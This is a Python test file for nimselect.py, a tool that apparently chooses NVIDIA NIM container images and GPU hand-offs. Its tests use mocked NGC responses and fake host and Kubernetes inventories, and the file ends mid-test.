def test_select_limits_the_number_of_images(tmp_path: Path) -> None:
    code, payload, _ = run_select(
        tmp_path, select_routes({f"{LLAMA_ID}:2.1.4": FITS}), LLAMA_ID, "--max-images", "1"
    )
    assert code == 0, payload
    assert considered(payload) == [("2.1.4", "newest", "published", "fits")]
    [note] = [n for n in payload["facts"]["notes"] if n.startswith("Not checked")]
    assert "--max-images 1" in note
    assert f"nvcr.io/{LLAMA_ID}:2.0.13" in note and f"nvcr.io/{SPARK_ID}" in note
    code, payload, _ = run_select(tmp_path, {}, LLAMA_ID, "--max-images", "0")
    assert code == 2
    assert payload["errors"][0]["code"] == "bad_input"


def test_select_with_unknown_gpus_stops_before_ngc(tmp_path: Path) -> None:
    mig = h100_env(gpus_known=False, conditions=[{"code": "mig_enabled", "message": "MIG is on"}])
    code, payload, requested = run_select(tmp_path, select_routes({}), env=mig)
    assert code == 3
    assert payload["errors"][0]["code"] == "gpus_unknown"
    assert requested == []


def test_select_unreachable_ngc_is_an_external_failure(tmp_path: Path) -> None:
    env_file = write_env(tmp_path, h100_env())
    with serve({}) as server:
        dead = ngc_env(server)
    code, payload = run_cli("nimselect.py", "select", LLAMA_ID, "--env", str(env_file), env=dead)
    assert code == 4
    assert payload["errors"][0]["code"] == "ngc_unreachable"


def test_select_never_takes_another_model_with_the_same_name_prefix(tmp_path: Path) -> None:
    """deepseek-r1-distill-* and -0528 are other models: listed in notes, never checked."""
    base = "nim/deepseek-ai/deepseek-r1"
    others = [f"{base}-0528", f"{base}-distill-llama-70b"]
    repo = {"name": "deepseek-r1", "tags": ["1.7.3", "1.6.0"], "latestTag": "1.7.3"}
    routes: dict[str, Any] = {
        f"/v2/repos/{base}": (200, repo),
        f"/v2/repos/{base}/images": images_body({"1.7.3": BOTH, "1.6.0": BOTH}),
        SEARCH_PATH: (200, search_body(base, *others)),
        meta_key(base, "1.7.3"): OTHER_GPU,
        meta_key(base, "1.6.0"): OTHER_GPU,
        meta_key(others[1], "1.5.2"): FITS,
    }
    code, payload, requested = run_select(tmp_path, routes, "deepseek-ai/deepseek-r1")
    assert code == 0, payload
    facts = payload["facts"]
    assert payload["state"] == "does_not_fit"
    assert {i["resource_id"] for i in facts["images_considered"]} == {base}
    assert (facts["resource_id"], facts["image_choice"]["image"]) == (base, f"nvcr.io/{base}:1.7.3")
    assert not any("0528" in path or "distill" in path for path in requested)
    [note] = [n for n in facts["notes"] if "other models" in n]
    assert all(other in note for other in others)


def test_select_checks_the_cpu_architecture_of_every_image(tmp_path: Path) -> None:
    """arm64 host: an amd64-only older image is rejected, and one NGC does not list is unknown."""
    routes = select_routes(
        {f"{LLAMA_ID}:2.1.4": OTHER_GPU, f"{LLAMA_ID}:2.0.13": FITS, f"{LLAMA_ID}:1.15.5": FITS},
        LLAMA_ID,
    )
    routes[f"/v2/repos/{LLAMA_ID}/images"] = images_body({"2.1.4": BOTH, "2.0.13": ["amd64"]})
    code, payload, _ = run_select(tmp_path, routes, env=h100_env(arch="arm64"))
    assert code == 0, payload
    assert considered(payload) == [
        ("2.1.4", "newest", "published", "does_not_fit"),
        ("2.0.13", "older", "published", "does_not_fit"),
        ("1.15.5", "older", "published", "unknown"),
    ]
    assert payload["facts"]["images_considered"][1]["rejected_counts"] == {
        "cpu_arch_unsupported": 1
    }
    facts = payload["facts"]
    assert (payload["state"], payload["next"], facts["tag"]) == ("unknown", "ask_user", "1.15.5")
    assert "arch_not_recorded" in facts["best_unconfirmed"]["reasons"]
    assert facts["handoff"]["verdict"] == "unknown"
    assert facts["handoff"]["image"] == f"nvcr.io/{LLAMA_ID}:1.15.5"
    # a tag the user named is checked the same way
    code, payload, _ = run_select(
        tmp_path, routes, LLAMA_ID, "--tag", "2.0.13", env=h100_env(arch="arm64")
    )
    assert code == 0, payload
    assert considered(payload) == [("2.0.13", "requested", "published", "does_not_fit")]
    code, payload, _ = run_select(tmp_path, routes, LLAMA_ID, "--tag", "2.0.13")
    assert considered(payload) == [("2.0.13", "requested", "published", "fits")]


def test_select_with_architectures_only_of_another_build_is_unknown(tmp_path: Path) -> None:
    """The record's amd64 is the RTX build's, and the image list of this gated repository answers
    403: the newest image's architectures are not recorded, so it is unknown, never fits."""
    forbidden = (403, {"requestStatus": {"statusCode": "FORBIDDEN", "requestId": "req-403"}})
    routes = {
        f"/v2/repos/{DISTILL_ID}": (200, DISTILL_REPO),
        f"/v2/repos/{DISTILL_ID}/images": forbidden,
        SEARCH_PATH: (200, search_body(DISTILL_ID)),
        meta_key(DISTILL_ID, "1.5.2"): FITS,
    }
    code, payload, _ = run_select(tmp_path, routes, DISTILL_ID)
    assert code == 0, payload
    facts = payload["facts"]
    assert considered(payload) == [("1.5.2", "newest", "published", "unknown")]
    assert (payload["state"], facts["best_unconfirmed"]["reasons"]) == (
        "unknown",
        ["arch_not_recorded"],
    )
    assert any("architectures of the" in n and "req-403" in n for n in facts["notes"])


def test_select_keeps_what_was_checked_when_ngc_goes_away(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    calls: list[str] = []

    def metadata(resource_id: str, tag: str) -> dict[str, Any] | None:
        calls.append(tag)
        if len(calls) > 1:
            raise ns.ScriptError("ngc_unreachable", "NGC went away", "Retry", ns.EXIT_EXTERNAL)
        return OTHER_GPU[1]

    monkeypatch.setattr(ngc_api, "get_metadata", metadata)
    env_file = write_env(tmp_path, h100_env())
    with serve(select_routes({}, LLAMA_ID)) as server:
        set_ngc_base(monkeypatch, server.base)
        with pytest.raises(SystemExit) as stop:
            nimselect.main(["select", LLAMA_ID, "--env", str(env_file)])
    assert stop.value.code == 4
    payload = json.loads(capsys.readouterr().out)
    assert payload["errors"][0]["code"] == "ngc_unreachable"
    assert considered(payload) == [("2.1.4", "newest", "published", "does_not_fit")]


# --- the GPUs a hand-off names ----------------------------------------------------------------


def inspect_host_file(tmp_path: Path, smi_csv: str) -> Path:
    env_file = tmp_path / "inspected.json"
    code, payload = run_cli(
        "nimselect.py",
        "inspect",
        "--cache-dir",
        str(tmp_path),
        "--out",
        str(env_file),
        env=host_tools(tmp_path, smi_csv),
    )
    assert code == 0, payload
    return env_file


def fit_profiles(tmp_path: Path, env_file: Path, *profiles: dict[str, Any]) -> dict[str, Any]:
    """fit llama 2.1.4 with these profiles as its --metadata-file; return the payload."""
    meta_file = tmp_path / "metadata.json"
    meta_file.write_text(json.dumps({"profiles": list(profiles)}), encoding="utf-8")
    with serve(repo_routes()) as server:
        code, payload = run_cli(
            "nimselect.py",
            "fit",
            LLAMA_ID,
            "--tag",
            "2.1.4",
            "--env",
            str(env_file),
            "--metadata-file",
            str(meta_file),
            env=ngc_env(server),
        )
    assert code == 0, payload
    return payload


def test_handoff_names_idle_gpus_and_skips_a_busy_one(tmp_path: Path) -> None:
    """GPU 3 has 47 GB in use: a TP4 profile gets GPUs 0, 1, 2 and 4, never 0-3."""
    env_file = inspect_host_file(tmp_path, "nvidia-smi-busy.csv")
    payload = fit_profiles(tmp_path, env_file, profile("tp4", tp=4))
    handoff = payload["facts"]["handoff"]
    assert (handoff["gpus"], handoff["gpu_ids"], handoff["gpu_count"]) == (
        "device=0,1,2,4",
        [0, 1, 2, 4],
        4,
    )
    [group] = payload["facts"]["environment_summary"]["groups"]
    assert group["idle_indices"] == [0, 1, 2, 4, 5, 6, 7]


def test_handoff_names_the_gpus_of_the_chosen_type_on_a_mixed_host(tmp_path: Path) -> None:
    """GPUs 0-1 are H100 NVL and GPU 2 an L40S: an L40S-only profile gets GPU 2. A count of 1
    would start it on GPU 0, an H100 NVL."""
    env_file = inspect_host_file(tmp_path, "nvidia-smi-mixed.csv")
    payload = fit_profiles(tmp_path, env_file, profile("l40s-only", pci="26b9:10de"))
    handoff = payload["facts"]["handoff"]
    assert (handoff["gpus"], handoff["gpu_ids"], handoff["gpu_name"]) == (
        "device=2",
        [2],
        "NVIDIA L40S",
    )


def inspect_k8s_file(tmp_path: Path, nodes: Path | None = None) -> Path:
    """inspect --target k8s of the fake kubectl's nodes (kube_tools); the env.json it saved."""
    env_file = tmp_path / "k8s.json"
    code, payload = run_cli(
        "nimselect.py",
        "inspect",
        "--target",
        "k8s",
        "--context",
        "default",
        "--namespace",
        "nim",
        "--out",
        str(env_file),
        env=kube_tools(tmp_path, nodes),
    )
    assert code == 0, payload
    return env_file


def test_handoff_on_kubernetes_is_a_gpu_count(tmp_path: Path) -> None:
    env_file = inspect_k8s_file(tmp_path)
    handoff = fit_profiles(tmp_path, env_file, profile("tp2", tp=2))["facts"]["handoff"]
    assert (handoff["gpus"], handoff["gpu_ids"], handoff["gpu_count"]) == (2, None, 2)
    # the profile records no CPU or memory need: nothing to request, nothing to place
    assert (handoff["cpu"], handoff["memory"], handoff["placement"]) == (None, None, None)


def two_node_fit(
    tmp_path: Path,
    needs: dict[str, Any],
    small: dict[str, str],
    labels: dict[str, str] | None = None,
) -> dict[str, Any]:
    """The reported cluster, through the real inspect and fit: two copies of the k3s fixture node,
    `large` with 16 CPUs and 128 GB, and `small` with the allocatable values `small` (cpu,
    memory, nvidia.com/gpu) and the labels `labels`. The profile `needs` fits; fit's facts."""
    node = fixture_json("env", "kubectl-nodes-h100nvl.json")["items"][0]
    items = []
    for name, allocatable, own_labels in (
        ("large", {"cpu": "16", "memory": "125000000Ki"}, {}),
        ("small", small, labels or {}),
    ):
        item = json.loads(json.dumps(node))
        item["metadata"]["name"] = name
        item["metadata"]["labels"].update(own_labels)
        item["status"]["allocatable"].update(allocatable)
        items.append(item)
    nodes = tmp_path / "nodes.json"
    nodes.write_text(json.dumps({"items": items}), encoding="utf-8")
    facts = fit_profiles(tmp_path, inspect_k8s_file(tmp_path, nodes), needs)["facts"]
    assert facts["verdict"] == "fits"
    return dict(facts)


PLACEMENT_8_CPUS_64_GB = (
    "Not every GPU node the pod can be placed on is known to have 8 CPU cores and 64 GB of host "
    "memory: a pod that requests only GPUs can be placed on any node with enough free GPUs. The "
    "deployment must request them or be pinned to a node that has them. Confirm with the user how "
    "it is placed before the hand-off."
)


def test_a_kubernetes_handoff_carries_the_cpus_and_memory_the_profile_needs(
    tmp_path: Path,
) -> None:
    """The reported case: two H100 NVL nodes, one with 16 CPUs and 128 GB, one with 4 CPUs and
    32 GB. A profile that needs 8 CPUs and 64 GB fits on the larger, but the hand-off gave only
    the GPU count, and a pod that requests only GPUs can be placed on the smaller. The hand-off
    carries the CPUs and memory as the pod's requests now, and says that placement needs the
    user's confirmation; when every node has them, it says nothing. A host hand-off is as
    before."""
    needs = {**profile("p8"), "min_cpu_count": 8, "system_memory_per_device_gb": 64.0}
    small = {"cpu": "4", "memory": "31250000Ki"}  # 32 GB
    handoff = two_node_fit(tmp_path, needs, small)["handoff"]
    assert (handoff["gpus"], handoff["cpu"], handoff["memory"]) == (1, 8, "64G")
    assert handoff["placement"] == PLACEMENT_8_CPUS_64_GB
    roomy = {"cpu": "12", "memory": "93750000Ki"}  # 96 GB: every node has room
    handoff = two_node_fit(tmp_path, needs, roomy)["handoff"]
    assert (handoff["cpu"], handoff["memory"], handoff["placement"]) == (8, "64G", None)
    host = fit_profiles(tmp_path, write_env(tmp_path, h100_env()), needs)["facts"]["handoff"]
    assert not {"cpu", "memory", "placement"} & set(host)


@pytest.mark.parametrize(
    ("gpus", "driver", "tp", "placement"),
    [
        ("4", "580.126.09", 1, PLACEMENT_8_CPUS_64_GB),
        ("8", "580.95.05", 1, PLACEMENT_8_CPUS_64_GB),
        ("1", "580.126.09", 2, None),
    ],
    ids=["fewer-gpus", "another-driver", "fewer-gpus-than-the-pod-requests"],
)
def test_placement_is_judged_on_every_gpu_node_the_pod_can_be_placed_on(
    tmp_path: Path, gpus: str, driver: str, tp: int, placement: str | None
) -> None:
    """The reported case with the small node (4 CPUs, 32 GB) in a GPU group of its own: the same
    GPU, but fewer GPUs or another driver. The profile fits on the large node's group, but a pod
    that requests only GPUs and names no node can be placed on the small node too, so placement
    needs confirmation as when the two nodes are one group. A node with fewer GPUs than the pod
    requests cannot take it: a TP2 profile says nothing of a one-GPU node."""
    needs = {**profile("p", tp=tp), "min_cpu_count": 8, "system_memory_per_device_gb": 64.0 / tp}
    small = {"cpu": "4", "memory": "31250000Ki", "nvidia.com/gpu": gpus}
    labels = {"nvidia.com/cuda.driver-version.full": driver}
    facts = two_node_fit(tmp_path, needs, small, labels)
    assert len(facts["groups"]) == 2
    handoff = facts["handoff"]
    assert (handoff["gpus"], handoff["cpu"], handoff["memory"]) == (tp, 8, "64G")
    assert handoff["placement"] == placement


def test_a_kubernetes_handoff_from_an_older_environment_file_uses_the_cluster_values() -> None:
    """A group saved before it had its smallest CPU count and memory: the smallest of the
    cluster's GPU nodes, which are no larger, say whether every node has room. Memory is per GPU
    times the GPUs, in decimal GB."""
    record = {"min_cpu_count": None, "system_memory_per_device_gb": 32.5, "gpus_required": 2}
    groups = [{"name": "NVIDIA-H100-NVL", "count": 8}]
    roomy = {"target": "k8s", "groups": groups, "cpu_count": 4, "memory_gb": 65.0}
    assert nimselect.handoff_resources(record, roomy) == {
        "cpu": None,
        "memory": "65G",
        "placement": None,
    }
    small = nimselect.handoff_resources(record, {**roomy, "memory_gb": 64.99})["placement"]
    assert small.startswith(
        "Not every GPU node the pod can be placed on is known to have 65 GB of host memory:"
    )


def test_handoff_without_idle_indices(tmp_path: Path) -> None:
    host = {"target": "host"}
    all_idle = {"count": 8, "idle": 8, "indices": list(range(8))}
    assert nimselect.handoff_gpus(all_idle, 2, host) == {
        "gpus": "device=0,1",
        "gpu_ids": [0, 1],
        "gpu_count": 2,
    }
    one_busy = {"count": 8, "idle": 7, "indices": list(range(8))}
    assert nimselect.handoff_gpus(one_busy, 2, host) == {
        "gpus": None,
        "gpu_ids": None,
        "gpu_count": 2,
    }
    env = h100_env()
    env["groups"][0].update(idle=7)
    del env["groups"][0]["idle_indices"]
    facts = fit_profiles(tmp_path, write_env(tmp_path, env), profile("tp1"))["facts"]
    assert facts["handoff"]["gpus"] is None
    assert any("Which GPUs are idle is not recorded" in w for w in facts["warnings"])


def test_handoff_asks_which_gpus_when_too_few_are_known_to_be_idle(tmp_path: Path) -> None:
    """6 of 8 GPUs are idle and the memory use of 2 is unknown: a TP8 profile is unknown
    (gpu_use_unknown) and the hand-off names no GPUs. The idle GPUs are recorded, so the warning
    says too few are known to be idle, not that the idle ones are not recorded."""
    env = h100_env()
    env["groups"][0].update(idle=6, idle_indices=list(range(6)), unknown_use=2)
    facts = fit_profiles(tmp_path, write_env(tmp_path, env), profile("tp8", tp=8))["facts"]
    assert "gpu_use_unknown" in facts["best_unconfirmed"]["reasons"]
    handoff = facts["handoff"]
    assert (handoff["gpus"], handoff["gpu_ids"], handoff["gpu_count"]) == (None, None, 8)
    assert (
        "Fewer GPUs are known to be idle than the profile needs; ask the user which GPUs of "
        "NVIDIA H100 NVL to use before the hand-off."
    ) in facts["warnings"]
    assert not any("not recorded" in warning for warning in facts["warnings"])


def test_fit_checks_the_cpu_architecture_of_an_older_tag(tmp_path: Path) -> None:
    """NGC's repository records the architectures of latestTag's image only: fit reads the tag's
    own from the image list, and an image no source records stays unknown."""
    routes = {**repo_routes(), f"/v2/repos/{LLAMA_ID}/images": images_body({"2.0.13": ["amd64"]})}
    meta_file = tmp_path / "metadata.json"
    meta_file.write_text(json.dumps({"profiles": [profile("fits-here")]}), encoding="utf-8")

    def fit_on(arch: str, tag: str) -> dict[str, Any]:
        env_file = write_env(tmp_path, h100_env(arch=arch))
        with serve(routes) as server:
            code, payload = run_cli(
                "nimselect.py",
                "fit",
                LLAMA_ID,
                "--tag",
                tag,
                "--env",
                str(env_file),
                "--metadata-file",
                str(meta_file),
                env=ngc_env(server),
            )
        assert code == 0, payload
        return payload

    arm = fit_on("arm64", "2.0.13")
    assert arm["state"] == "does_not_fit"
    assert arm["facts"]["rejected"]["counts"] == {"cpu_arch_unsupported": 1}
    assert fit_on("amd64", "2.0.13")["state"] == "fits"
    unlisted = fit_on("amd64", "1.15.5")
    assert unlisted["state"] == "unknown"
    assert unlisted["facts"]["best_unconfirmed"]["reasons"] == ["arch_not_recorded"]


def test_an_html_proxy_page_is_an_error_not_an_empty_answer(tmp_path: Path) -> None:
    """A proxy that answers 200 with an HTML page: fit and select fail with exit 4, never
    does_not_fit with no profiles."""
    page = "<html><body>Sign in to the proxy</body></html>"
    env_file = write_env(tmp_path, h100_env())
    with serve({REPO_PATH: (200, page), METADATA_PATH: (200, page)}) as server:
        code, payload = run_cli(
            "nimselect.py",
            "fit",
            LLAMA_ID,
            "--tag",
            "2.1.4",
            "--env",
            str(env_file),
            env=ngc_env(server),
        )
    assert code == 4, payload
    assert (payload["ok"], payload["next"]) == (False, "fix_errors")
    assert payload["errors"][0]["code"] == "ngc_bad_response"
    # Only the metadata answers are proxy pages: select records each and fails with that code.
    code, payload, _ = run_select(tmp_path, {**select_routes({}), METADATA_PATH: (200, page)})
    assert code == 4, payload
    assert payload["errors"][0]["code"] == "ngc_bad_response"
    assert payload["errors"][0]["fix"] == ngc_api.BAD_RESPONSE_FIX
    errors = {item["error_code"] for item in payload["facts"]["images_considered"]}
    assert errors == {"ngc_bad_response"}


# --- a NIM whose metadata lists no profile ------------------------------------------------------


@pytest.mark.parametrize("body", [{"profiles": []}, {"profiles": ["x", 1]}])
def test_fit_with_no_profiles_is_no_metadata_never_does_not_fit(
    tmp_path: Path, body: dict[str, Any]
) -> None:
    env_file = write_env(tmp_path, h100_env())
    with serve({**repo_routes(), METADATA_PATH: (200, body)}) as server:
        code, payload = run_cli(
            "nimselect.py", "fit", LLAMA_ID, "--tag", "2.1.4", "--env", str(env_file),
            env=ngc_env(server),
        )  # fmt: skip
    assert code == 3, payload
    assert (payload["state"], payload["next"]) == ("no_metadata", "ask_user")
    error = payload["errors"][0]
    assert error["code"] == "no_metadata"
    assert error["message"] == (
        "the NIM Metadata API has no profiles for nvcr.io/nim/meta/llama-3.1-8b-instruct:2.1.4"
    )
    assert "list-model-profiles" in error["fix"]
    assert payload["facts"]["tags_to_try"]
    assert "handoff" not in payload["facts"]


def test_fit_with_a_metadata_file_that_lists_no_profiles(tmp_path: Path) -> None:
    env_file = write_env(tmp_path, h100_env())
    empty = tmp_path / "empty.json"
    empty.write_text(json.dumps({"profiles": []}), encoding="utf-8")
    with serve(repo_routes()) as server:
        code, payload = run_cli(
            "nimselect.py", "fit", LLAMA_ID, "--tag", "2.1.4", "--env", str(env_file),
            "--metadata-file", str(empty), env=ngc_env(server),
        )  # fmt: skip
    assert code == 3, payload
    assert payload["errors"][0]["code"] == "no_metadata"
    assert payload["errors"][0]["message"].startswith(f"{empty} lists no profiles for ")


def test_select_skips_an_image_whose_metadata_lists_no_profiles(tmp_path: Path) -> None:
    empty: tuple[int, dict[str, Any]] = (200, {"profiles": []})
    routes = select_routes({f"{LLAMA_ID}:2.1.4": empty, f"{LLAMA_ID}:2.0.13": FITS})
    code, payload, _ = run_select(tmp_path, routes)
    assert code == 0, payload
    assert considered(payload)[:3] == [
        ("2.1.4", "newest", "not_published", None),
        ("1.0.0-variant", "variant", "not_published", None),
        ("2.0.13", "older", "published", "fits"),
    ]
    facts = payload["facts"]
    assert (payload["state"], facts["tag"], facts["image_choice"]["kind"]) == (
        "fits",
        "2.0.13",
        "older",
    )
    assert "2.1.4: no published profiles" in facts["image_choice"]["reason"]
    # No image lists a profile: no_metadata (exit 3), never does_not_fit.
    code, payload, _ = run_select(tmp_path, {**select_routes({}), METADATA_PATH: empty})
    assert code == 3, payload
    assert payload["errors"][0]["code"] == "no_metadata"
    assert all(item["verdict"] is None for item in payload["facts"]["images_considered"])


# --- install folders -------------------------------------------------------------------------


@pytest.mark.parametrize(
    "location", [".agents/skills", ".claude/skills", "home/.claude/skills", "my skills/with space"]
)
def test_scripts_run_from_any_install_folder(tmp_path: Path, location: str) -> None:
    """SKILL.md runs python3 -I "<SKILL_DIR>/scripts/nimselect.py" from the project folder: it
    works wherever the skill is installed, with neither the script's folder nor PYTHONPATH on
    sys.path. Only PATH reaches this direct run (a TEST_* hook needs run_cli's runner)."""
    scripts = tmp_path / location / "nim-select" / "scripts"
    shutil.copytree(SCRIPTS, scripts, ignore=shutil.ignore_patterns("__pycache__"))
    project = tmp_path / "project dir"
    project.mkdir()
    env_file = project / "env.json"
    proc = subprocess.run(
        [sys.executable, "-I", str(scripts / "nimselect.py"), "inspect", "--out", str(env_file),
         "--cache-dir", str(project)],
        cwd=project,
        env={**os.environ, "PATH": host_tools(tmp_path)["PATH"]},
        capture_output=True,
        text=True,
        stdin=subprocess.DEVNULL,
        timeout=120,
        check=False,
    )  # fmt: skip
    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert json.loads(proc.stdout)["state"] == "inspected"
    assert json.loads(env_file.read_text(encoding="utf-8"))["groups"][0]["count"] == 8


# --- moving aliases, image lists and the hand-off ----------------------------------------------

QWEN35_ID = "nim/qwen/qwen3.5-35b-a3b"
QWEN35_TAGS = ["latest", "1.7.0-variant", "1.7", "1"]
QWEN_NEXT_ID = "nim/qwen/qwen3-next-80b-a3b-instruct"
QWEN_NEXT_TAGS = ["1.5.0-variant", "1.5", "1.0", "1", "1.0.0-variant", "latest"]
FORBIDDEN = (403, {"requestStatus": {"statusCode": "FORBIDDEN", "requestId": "req-403"}})


def same_image(tags: list[str], digest: str = "sha256:ce44d061582b") -> tuple[int, dict[str, Any]]:
    """An image list in which every tag is one image (nim/qwen/qwen3.5-35b-a3b on 2026-11-04)."""
    variants = [{"os": "linux", "architecture": a} for a in BOTH]
    images = [{"tag": t, "digest": digest, "architectureVariants": variants} for t in tags]
    return 200, {"images": images}


@pytest.mark.parametrize(
    ("tags", "current", "digests", "expected"),
    [
        (QWEN35_TAGS, "1.7.0-variant", None, []),
        (QWEN_NEXT_TAGS, "1.5.0-variant", None, ["1.0.0-variant"]),
        (["1.2.0", "1.1", "1.0.0-rc1", "1.0.0"], "1.2.0", None, ["1.1", "1.0.0"]),
        (
            ["1", "1.1", "latest", "1.10.0"],
            "1.10.0",
            dict.fromkeys(["1", "1.1", "1.10.0"], "d"),
            [],
        ),
        (
            ["2.0.0", "1.9", "1.9.0-rc1", "1.8.0", "latest"],
            "2.0.0",
            {"1.9": "d", "1.9.0-rc1": "d"},
            ["1.8.0"],
        ),
        (["2.0.0-rc1", "2.0", "1.9.0"], "2.0.0-rc1", None, ["1.9.0"]),
    ],
    ids=[
        "qwen3.5-35b-a3b",
        "qwen3-next-80b-a3b-instruct",
        "alias-without-build",
        "rerank-500m",
        "alias-of-a-prerelease",
        "alias-of-a-prerelease-without-metadata",
    ],
)
def test_tags_to_try_are_other_builds(
    tags: list[str], current: str, digests: dict[str, str] | None, expected: list[str]
) -> None:
    """Never an alias of the image that has no metadata; other aliases as the build they stand
    for; suffixed builds kept, prereleases left out."""
    assert nimselect.tags_to_try({"tags": tags}, current, digests) == expected


def test_resolve_takes_the_build_the_moving_aliases_point_to() -> None:
    """nim/nvidia/nemotron-3-super-120b-a12b-experimental: `1.8`, `1` and `latest` are the
    1.8.3-variant image; the plain 1.8.1 is an older build."""
    rid = "nim/nvidia/nemotron-3-super-120b-a12b-experimental"
    tags = ["1.8.3-variant", "1.8.2-variant", "1.8", "1", "1.8.1-variant", "1.8.1", "latest"]
    repo = {"name": rid.rsplit("/", 1)[-1], "tags": tags, "latestTag": "latest"}
    newest = ("latest", "1", "1.8", "1.8.3-variant")
    images = same_image(list(newest), "sha256:e8355971fc7e")[1]["images"]
    images += same_image(["1.8.1", "1.8.1-variant"], "sha256:a7e96e45d2ad")[1]["images"]
    routes = {f"/v2/repos/{rid}": (200, repo), f"/v2/repos/{rid}/images": (200, {"images": images})}
    with serve(routes) as server:
        code, payload = run_cli("nimselect.py", "resolve", rid, env=ngc_env(server))
    assert code == 0, payload
    assert (payload["facts"]["tag"], payload["facts"]["tag_source"]) == (
        "1.8.3-variant",
        "newest_version",
    )


@pytest.mark.parametrize("args", [["--tag", "1.7"], []])
def test_select_replaces_a_requested_moving_alias_with_its_build(
    tmp_path: Path, args: list[str]
) -> None:
    model = QWEN35_ID if args else f"nvcr.io/{QWEN35_ID}:1"
    routes = {
        f"/v2/repos/{QWEN35_ID}": (200, {"name": "qwen3.5-35b-a3b", "tags": QWEN35_TAGS}),
        f"/v2/repos/{QWEN35_ID}/images": same_image(QWEN35_TAGS),
        meta_key(QWEN35_ID, "1.7.0-variant"): FITS,
    }
    code, payload, requested = run_select(tmp_path, routes, model, *args)
    assert code == 0, payload
    facts = payload["facts"]
    assert considered(payload) == [("1.7.0-variant", "requested", "published", "fits")]
    assert facts["handoff"]["image"] == f"nvcr.io/{QWEN35_ID}:1.7.0-variant"
    assert any("is a moving tag" in n and "the same image digest" in n for n in facts["notes"])
    assert not any(path.startswith(SEARCH_PATH) for path in requested)


def test_select_falls_back_to_the_older_build_not_its_alias(tmp_path: Path) -> None:
    """nim/qwen/qwen3-next-80b-a3b-instruct: the older line is 1.0.0-variant, never the moving
    alias 1.0. Its image list is not public, so the older image's CPU architectures are unknown."""
    repo = {
        "name": "qwen3-next-80b-a3b-instruct",
        "tags": QWEN_NEXT_TAGS,
        "latestTag": "1.5.0-variant",
        "latestArchitectureVariants": [{"os": "linux", "architecture": "amd64"}],
    }
    routes = {
        f"/v2/repos/{QWEN_NEXT_ID}": (200, repo),
        f"/v2/repos/{QWEN_NEXT_ID}/images": FORBIDDEN,
        SEARCH_PATH: (200, search_body(QWEN_NEXT_ID)),
        meta_key(QWEN_NEXT_ID, "1.5.0-variant"): TOO_BIG,
        meta_key(QWEN_NEXT_ID, "1.0.0-variant"): FITS,
    }
    code, payload, _ = run_select(tmp_path, routes, QWEN_NEXT_ID)
    assert code == 0, payload
    assert considered(payload) == [
        ("1.5.0-variant", "newest", "published", "does_not_fit"),
        ("1.0.0-variant", "older", "published", "unknown"),
    ]
    facts = payload["facts"]
    assert facts["handoff"]["image"] == f"nvcr.io/{QWEN_NEXT_ID}:1.0.0-variant"
    assert facts["best_unconfirmed"]["reasons"] == ["arch_not_recorded"]
    assert sum("req-403" in note for note in facts["notes"]) == 1


@pytest.mark.parametrize("newest_vram", [None, 20.0], ids=["no-vram", "vram-recorded"])
def test_select_prefers_the_build_for_this_gpu_when_it_confirms_more(
    tmp_path: Path, newest_vram: float | None
) -> None:
    """One RTX 6000 Ada: the newest image's profile is GPU-agnostic and untested there; the
    1.8.0-RTX build's profile is built for it but records no VRAM. Both are unknown. The build
    for this GPU is taken only when it leaves no check open that the newest one leaves closed:
    when the newest records its VRAM need, it stays."""
    rtx = h100_env()
    rtx["groups"][0].update(name="NVIDIA RTX 6000 Ada Generation", pci_device_id="26b1:10de")
    rtx["groups"][0]["pci_device_ids"] = ["26b1:10de"]
    generic = {"profile_id": "generic", "precision": "bf16", "tested_gpu_devices": ["2330:10de"]}
    if newest_vram is not None:
        generic["min_vram_per_device_gb"] = newest_vram
    built = {"profile_id": "rtx", "gpu_device": "26b1:10de", "precision": "fp8"}
    routes = select_routes(
        {
            f"{LLAMA_ID}:2.1.4": meta(generic),
            f"{SPARK_ID}:1.0.0-variant": OTHER_GPU,
            f"{LLAMA_ID}:1.8.0-RTX": meta(built),
        }
    )
    code, payload, _ = run_select(tmp_path, routes, env=rtx)
    assert code == 0, payload
    assert considered(payload)[:3] == [
        ("2.1.4", "newest", "published", "unknown"),
        ("1.0.0-variant", "variant", "published", "does_not_fit"),
        ("1.8.0-RTX", "variant", "published", "unknown"),
    ]
    facts = payload["facts"]
    checked = facts["images_considered"]
    assert [i["tier"] for i in checked[:3]] == ["agnostic", None, "direct"]
    assert checked[2]["reasons"] == ["vram_not_recorded"]
    choice = facts["image_choice"]
    if newest_vram is None:
        assert checked[0]["reasons"] == ["gpu_not_tested", "vram_not_recorded"]
        assert (choice["kind"], choice["image"]) == ("variant", f"nvcr.io/{LLAMA_ID}:1.8.0-RTX")
        reason = choice["reason"]
        assert "built for this GPU and leaves fewer checks open than that of 2.1.4" in reason
        assert facts["best_unconfirmed"]["reasons"] == ["vram_not_recorded"]
    else:
        assert checked[0]["reasons"] == ["gpu_not_tested"]
        assert (choice["kind"], choice["image"]) == ("newest", f"nvcr.io/{LLAMA_ID}:2.1.4")
        assert choice["reason"].endswith("this one comes first")
        assert facts["best_unconfirmed"]["reasons"] == ["gpu_not_tested"]


def test_select_names_each_unread_image_list_once(tmp_path: Path) -> None:
    """Neither image list is public. The newest image's CPU architectures come from its record
    (one note names the 403); the repo's other images are arch_not_recorded, said without the
    403 again; the variant's own record note stays."""
    spark = {
        "name": "llama-3.1-8b-instruct-dgx-spark",
        "tags": ["1.0.0-variant", "latest"],
        "latestTag": "latest",
        "latestArchitectureVariants": [{"os": "linux", "architecture": "arm64"}],
    }
    spark_403 = (403, {"requestStatus": {"statusCode": "FORBIDDEN", "requestId": "req-spark"}})
    routes = select_routes({f"{LLAMA_ID}:2.1.4": OTHER_GPU, f"{LLAMA_ID}:2.0.13": FITS})
    routes.update(
        {
            f"{REPO_PATH}/images": FORBIDDEN,
            f"/v2/repos/{SPARK_ID}": (200, spark),
            f"/v2/repos/{SPARK_ID}/images": spark_403,
        }
    )
    code, payload, _ = run_select(tmp_path, routes)
    assert code == 0, payload
    notes = payload["facts"]["notes"]
    assert sum("req-403" in note for note in notes) == 1
    assert any(f"the other {LLAMA_ID} images were not read either" in note for note in notes)
    [spark_note] = [note for note in notes if "req-spark" in note]
    assert "1.0.0-variant come from the repository record" in spark_note


def test_select_checks_the_build_a_bare_alias_stands_for(tmp_path: Path) -> None:
    """deepseek-r1-distill-llama-8b, image list not public: `1` is checked as 1.5.2 (the Metadata
    API gives both the same profiles), never as the newer 1.8.0-RTX, a build for RTX GPUs."""
